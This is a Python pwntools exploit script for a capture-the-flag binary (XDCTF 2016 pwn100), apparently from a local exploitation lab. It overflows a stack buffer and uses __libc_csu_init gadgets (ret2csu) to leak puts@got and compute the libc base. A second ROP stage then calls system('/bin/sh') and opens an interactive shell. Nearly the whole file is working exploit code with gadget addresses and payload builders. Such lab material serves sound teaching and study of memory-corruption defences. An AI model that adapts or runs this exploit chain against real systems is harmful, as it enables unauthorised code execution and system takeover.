#!/usr/bin/env python3
"""ret2csu -- 64-bit __libc_csu_init gadget abuse (2016-XDCTF-pwn100).

The target (bin/advanced/pwn100) is a 64-bit ELF with NX on, PIE off and no
``write`` import.  ``vuln()`` reads exactly 0xc8 bytes into a 0x40-byte stack
buffer, so we can build a ROP chain but have no direct leak primitive.  The
classic trick is to use the two gadgets at the end of ``__libc_csu_init``:

    0x40075a: pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
    0x400740: mov rdx, r13; mov rsi, r14; mov edi, r15d; call [r12+rbx*8]
              ... ; add rsp, 8; pop ... ; ret

With rbx=0, rbp=1, r12=&puts@got, r15=&puts@got we can call
``puts(puts@got)`` and leak the libc base, then return to ``vuln`` for a second
round that calls ``system("/bin/sh")`` via ``pop rdi; ret``.

Architecture note: the target is x86-64, so it needs the amd64 rootfs for the
emulated verification (``python env/make_rootfs.py --arch amd64``).
"""
from __future__ import annotations

import json
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from pwn import ELF, context, flat, log, p64, u64  # noqa: E402

from common import pwnkit  # noqa: E402

LAB_ROOT = Path(__file__).resolve().parents[2]
BIN = LAB_ROOT / "bin" / "advanced" / "pwn100"
LIBC = json.loads((LAB_ROOT / "bin" / "libc_db.json").read_text(encoding="utf-8"))["2.23-amd64"]

OFFSET = 0x48          # buf(0x40) + saved rbp
READ_LEN = 0xC8        # vuln() reads exactly this many bytes
CSU_POP = 0x40075A     # pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
CSU_CALL = 0x400740    # mov rdx,r13; mov rsi,r14; mov edi,r15d; call [r12+rbx*8]
PUTS_GOT = 0x601018
VULN = 0x40068E
RET = 0x400596         # plain ret, used for 16-byte stack alignment


def build_stage1(return_to: int = VULN) -> bytes:
    """puts(puts@got) via __libc_csu_init, then re-enter vuln()."""
    chain = flat(
        p64(CSU_POP),
        p64(0),            # rbx
        p64(1),            # rbp -> loop ends after one call
        p64(PUTS_GOT),     # r12: GOT slot holding puts
        p64(0),            # r13 -> rdx
        p64(0),            # r14 -> rsi
        p64(PUTS_GOT),     # r15 -> edi (argument of puts)
        p64(CSU_CALL),
        b"\x00" * 56,      # add rsp,8 + pop rbx/rbp/r12/r13/r14/r15
        p64(return_to),
    )
    return (b"A" * OFFSET + chain).ljust(READ_LEN, b"\x00")


def build_stage2(libc_base: int) -> bytes:
    """pop rdi; ret -> "/bin/sh" -> system(...)"""
    pop_rdi = libc_base + LIBC["pop_rdi"]
    system = libc_base + LIBC["system"]
    binsh = libc_base + LIBC["bin_sh"]
    chain = flat(p64(pop_rdi), p64(binsh), p64(RET), p64(system), p64(0))
    return (b"A" * OFFSET + chain).ljust(READ_LEN, b"\x00")


def libc_base_from_leak(leak: int) -> int:
    base = leak - LIBC["puts"]
    if base & 0xFFF:
        raise ValueError(f"leak {leak:#x} does not give a page-aligned libc base")
    return base


def exploit(io) -> None:
    io.send(build_stage1())
    io.recvuntil(b"bye~\n")
    leak = u64(io.recv(6).ljust(8, b"\x00"))
    base = libc_base_from_leak(leak)
    log.success(f"leaked puts = {leak:#x} -> libc base = {base:#x}")
    io.send(build_stage2(base))
    io.interactive()


def main() -> int:
    args = pwnkit.parse_args()
    context.clear(arch="amd64", os="linux", endian="little")
    context.log_level = "warn" if args.quiet else "info"
    context.binary = elf = ELF(str(BIN), checksec=False)
    if elf.bits != 64:
        raise SystemExit("[!] this exploit expects a 64-bit target")
    if args.payload_out:
        pwnkit.dump_payload(args.payload_out, build_stage1())
        return 0
    io = pwnkit.start(BIN, args)
    exploit(io)
    return 0


if __name__ == "__main__":
    sys.exit(main())
